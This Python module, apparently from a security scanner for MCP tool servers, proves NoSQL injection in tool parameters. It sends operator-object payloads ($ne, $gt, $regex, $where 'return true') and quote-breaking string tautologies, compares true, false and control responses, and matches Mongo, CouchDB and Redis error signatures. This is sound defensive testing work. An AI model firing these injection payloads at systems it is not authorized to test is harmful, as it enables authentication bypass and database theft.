"""exploit.nosqli — canary-proven NoSQL injection (gated --exploit).

An untrusted tool parameter flows unsanitized into a document/KV query (MongoDB/Mongoose,
CouchDB Mango, Redis) where it is parsed as query OPERATORS, server-side JS, or wire syntax
instead of a literal value — letting an attacker rewrite the query's logic (auth bypass, data
exfiltration). Proven two NON-DESTRUCTIVE, zero-FP ways (see
research/mcp-vuln-detection/results/NoSQL_Injection.json):

  (1) BOOLEAN-DIFFERENTIAL in TWO contexts (inverse-must-flip). For each candidate param send a
      semantically-TRUE probe, a semantically-FALSE probe, and a benign literal control:
        * OPERATOR-OBJECT: {"$ne":"__never__"} (matches all) vs {"$in":["__never__"]} (matches
          none) vs the literal string "__never__". Operator-objects affect ONLY NoSQL/JSON sinks
          (a SQL sink treats them as a literal), so this also disambiguates SQLi cross-fire.
        * STRING: `'||'1'=='1` (always true) vs `'||'1'=='2` (always false), and match-safe
          `' && 'a'=='a` vs `' && 'a'=='b`.
      A finding requires TRUE != FALSE AND FALSE ~= literal-control (after the payload is stripped
      from every response), which kills reflection and coincidental 500s in one condition.
  (2) ERROR-BASED — an operator-object / syntax-break probe elicits an ENGINE-SPECIFIC parser error
      (Mongo `unknown operator: $`, Mongoose `CastError ... (type Object)`, CouchDB `Invalid
      operator: $` / `no_usable_index`, Redis `-ERR Protocol error` / `WRONGTYPE`) the benign
      control did not — never a generic SQL/shell/template error.

Only read-only operators ($ne/$gt/$regex:'.*'/$exists), constant $where (`return true/false`), and
syntax-break probes are ever sent — never $where:while(1), ReDoS, $out/$merge, Redis writes, or
blind char-by-char exfil loops.
"""
from __future__ import annotations

import difflib
import json
import re

from . import exploit
from .base import Module, register
from .models import Severity
from .modules_exploit import _cid, _client, _f, _injection_confirmed, _tools


@register
class ExploitNoSQLi(Module):
    name = "exploit.nosqli"
    severity = "high"
    requires_exploit = True
    safe = True
    description = ("Prove NoSQL injection via a tool parameter — boolean-differential in operator-object "
                   "and string contexts (inverse-must-flip, payload-stripped, FALSE~=control) or an "
                   "engine-specific parser error. Engine-agnostic (Mongo/Mongoose/CouchDB/Redis) and non-destructive.")
    taxonomy = {"ms": "NoSQL injection", "owasp_asi": "ASI05", "owasp_llm": "LLM06",
                "atlas": "AML.T0051", "maestro": "L4"}
    detection = ("Inject read-only NoSQL canaries into tool params: an operator-object {\"$ne\":..} / string "
                 "tautology whose semantically-TRUE and -FALSE forms diverge while the FALSE form matches a "
                 "benign literal control (boolean-differential, payload stripped), or an engine-specific parser "
                 "error (Mongo 'unknown operator: $', Mongoose CastError '(type Object)', Couch 'Invalid operator', "
                 "Redis '-ERR Protocol error'/'WRONGTYPE') the control does not emit. Operator-objects affect only "
                 "NoSQL/JSON sinks, so SQLi cross-fire is excluded. No writes or DoS payloads are ever sent.")

    _PARAM_PRIORITY = re.compile(
        r"^(username|user|password|passwd|pass|login|email|id|.*_id|name|query|q|search|filter|"
        r"selector|where|field|key|value|term|keyword|category|cat|user_?name|account|role|"
        r"sort|order|order_?by|match|find|lookup|doc|document|record)$", re.I)
    _MAX_TOOLS = 12
    _MAX_PARAMS = 2

    _NEVER = "__never_matches_mcpl__"

    # ENGINE-SPECIFIC signatures only — NEVER generic (a bare "syntax error" cross-fires onto SQLi/
    # shell/template). Precision also comes from the control differential (benign value must be clean).
    _NOSQL_ERR = re.compile(
        r"unknown operator: \$|unknown top level operator|\$where is not (?:allowed|supported)|"
        r"MongoServerError|MongoError|pymongo\.errors|OperationFailure|BSONError|BSONTypeError|"
        r"Cast to \w+ failed|CastError|StrictModeError|\$regex must be a string|"
        r"Invalid operator: \$|no_usable_index|no matching index found|mango_|"
        r"WRONGTYPE|-ERR unknown command|-ERR Protocol error|-ERR wrong number of arguments|"
        r"NOSCRIPT|user_script:", re.I)

    # (label, TRUE-value, FALSE-value, literal-control) — the operator-object context.
    def _operator_triples(self):
        n = self._NEVER
        return (
            ("$ne",     {"$ne": n},        {"$in": [n]},              n),
            ("$gt",     {"$gt": ""},       {"$exists": False},        n),
            ("$regex",  {"$regex": ".*"},  {"$regex": "^" + n + "$"}, n),
            ("$exists", {"$exists": True}, {"$exists": False},        n),
        )

    # String-context TRUE/FALSE tautologies (breakout of a quoted value inside a $where JS string).
    def _string_pairs(self, rid):
        return (
            (rid + "' || '1'=='1", rid + "' || '1'=='2"),
            (rid + "' && 'a'=='a", rid + "' && 'a'=='b"),
            (rid + "'||1==1||'a'=='", rid + "'||1==2||'a'=='"),
        )

    # Error-based probes: operator-objects + a constant $where + a syntax break.
    def _error_probes(self, rid):
        n = self._NEVER
        return (
            {"$ne": n}, {"$gt": ""}, {"$where": "return true"}, rid + "'\"\\{};$",
        )

    @staticmethod
    def _norm(s, *strip):
        s = s or ""
        for p in strip:
            if p:
                s = s.replace(p, "")
        return re.sub(r"\s+", " ", s.strip().lower())[:2000]

    @staticmethod
    def _sim(a, b):
        if not a and not b:
            return 1.0
        if not a or not b:
            return 0.0
        return difflib.SequenceMatcher(None, a, b).ratio()

    @staticmethod
    def _strips(*vals):
        """String forms of a payload to strip before comparison (json + python repr), reflection-proof."""
        out = []
        for v in vals:
            if v is None:
                continue
            if isinstance(v, str):
                out.append(v)
            else:
                out.append(json.dumps(v))
                out.append(str(v))
        return out

    def _params(self, tool):
        props = ((getattr(tool, "input_schema", {}) or {}).get("properties", {}) or {})
        cands = [str(n) for n, spec in props.items()
                 if ((spec or {}).get("type") or "string") in ("string", "object")]
        if not cands:  # fall back to any param (a permissive sink may accept an object anyway)
            cands = [str(n) for n in props.keys()]
        cands.sort(key=lambda n: 0 if self._PARAM_PRIORITY.match(n) else 1)
        return cands

    def _call(self, cl, t, p, value, ep):
        return exploit.attempt(cl, t.name, exploit.build_args(t, p, value), "nosqli", ep.target)

    def _boolean(self, cl, t, p, ctrl, ep):
        """Return (context, label) if an inverse-flipping boolean differential is proven, else None."""
        nc = self._norm(ctrl)
        # operator-object context
        for label, vt, vf, vlit in self._operator_triples():
            lit = self._call(cl, t, p, vlit, ep)
            rt = self._call(cl, t, p, vt, ep)
            rf = self._call(cl, t, p, vf, ep)
            strip = self._strips(vt, vf, vlit)
            nlit, nt, nf = self._norm(lit, *strip), self._norm(rt, *strip), self._norm(rf, *strip)
            # TRUE diverges from FALSE; FALSE tracks the literal control (kills reflection + stray 500s)
            if nt != nf and self._sim(nlit, nf) >= 0.9 and self._sim(nlit, nt) < 0.6:
                return ("operator-object", label)
        # string context
        for vt, vf in self._string_pairs("mcpl" + _cid()):
            rt = self._call(cl, t, p, vt, ep)
            rf = self._call(cl, t, p, vf, ep)
            strip = self._strips(vt, vf)
            nt, nf = self._norm(rt, *strip), self._norm(rf, *strip)
            if nt != nf and self._sim(nc, nf) >= 0.9 and self._sim(nc, nt) < 0.6:
                return ("string ($where JS)", "'||'1'=='1 vs '2")
        return None

    def _error_based(self, cl, t, p, ctrl, ep):
        """Return (probe_repr, signature) if an engine-specific parser error is elicited, else None."""
        for probe in self._error_probes("mcpl" + _cid()):
            r = self._call(cl, t, p, probe, ep)
            m = self._NOSQL_ERR.search(r)
            if m and not self._NOSQL_ERR.search(ctrl):
                pr = probe if isinstance(probe, str) else json.dumps(probe)
                return (pr, m.group(0)[:60])
        return None

    def _probe_tool(self, cl, t, params, ep):
        for p in params[:self._MAX_PARAMS]:
            ctrl = self._call(cl, t, p, "mcpl" + _cid(), ep)
            if self._NOSQL_ERR.search(ctrl):
                continue  # tool errors on benign input -> not a clean signal
            eb = self._error_based(cl, t, p, ctrl, ep)
            if eb:
                pr, sig = eb
                return (p, "error-based (" + sig + ")", "%s -> %s" % (pr, sig))
            bd = self._boolean(cl, t, p, ctrl, ep)
            if bd:
                context, label = bd
                return (p, "boolean-differential / " + context,
                        "TRUE!=FALSE, FALSE~=control via " + label)
        return None

    def run(self, ctx):
        ep = ctx.endpoint
        if not ep or ep.capabilities.get("error"):
            return []
        out = []
        try:
            cl = _client(ctx)
            probed = 0
            for t in _tools(ctx, cl):
                name, desc = (t.name or ""), (t.description or "")
                if exploit.is_destructive(name, desc) or exploit.writes_state(name):
                    continue
                params = self._params(t)
                if not params:
                    continue
                if probed >= self._MAX_TOOLS:
                    break
                probed += 1
                hit = self._probe_tool(cl, t, params, ep)
                if hit:
                    p, technique, ev = hit
                    if _injection_confirmed(technique):
                        out.append(_f(self.name,
                                      "NoSQL injection in tool '" + name + "' (" + technique + ")",
                                      Severity.HIGH,
                                      "Tool '" + name + "' passes parameter '" + p + "' unsanitized into a NoSQL "
                                      "(MongoDB/Mongoose/CouchDB/Redis) query, where it is parsed as query operators or "
                                      "server-side logic instead of a literal value. Proven via " + technique + " (" + ev +
                                      ") using read-only canaries — an attacker can bypass authentication and read or "
                                      "exfiltrate database contents through this parameter.",
                                      "%s(%s): %s" % (name, p, ev), self.taxonomy, ep.target,
                                      "Never pass raw request input into a query object; reject/cast values to the expected "
                                      "scalar type (strings stay strings — no operator-objects); use a schema/validator, "
                                      "parameterized queries, and least-privilege DB accounts.",
                                      self.detection,
                                      "Authentication bypass and full database read/exfiltration — and, where server-side "
                                      "JS ($where) or Lua/EVAL is reachable, escalation toward code execution."))
                    else:
                        # operator-object / boolean-differential: an INDICATION, not proof.
                        out.append(_f(self.name,
                                      "Possible NoSQL injection in tool '" + name + "' (" + technique + " — indication, unconfirmed)",
                                      Severity.MEDIUM,
                                      "Tool '" + name + "' shows a boolean/operator-differential response on parameter '" + p + "' (" + ev + "). "
                                      "This is an INDICATION consistent with NoSQL operator injection but NOT proof — on a tool that forwards "
                                      "the value to a backend HTTP API (no document store behind it) the same divergence comes from input "
                                      "reflection or differential validation. Confirm with an engine-specific parser error, a $where/sleep "
                                      "time delay, or out-of-band before treating as exploitable.",
                                      "%s(%s): %s" % (name, p, ev), self.taxonomy, ep.target,
                                      "Reject/cast values to the expected scalar type (no operator-objects); use a schema/validator. "
                                      "Triage this indication before acting on it.",
                                      self.detection,
                                      "IF confirmed: authentication bypass and full database read. As reported it is an unconfirmed indication.",
                                      confirmation="suspected", confidence="low"))
            cl.close()
        except Exception:
            pass
        return out
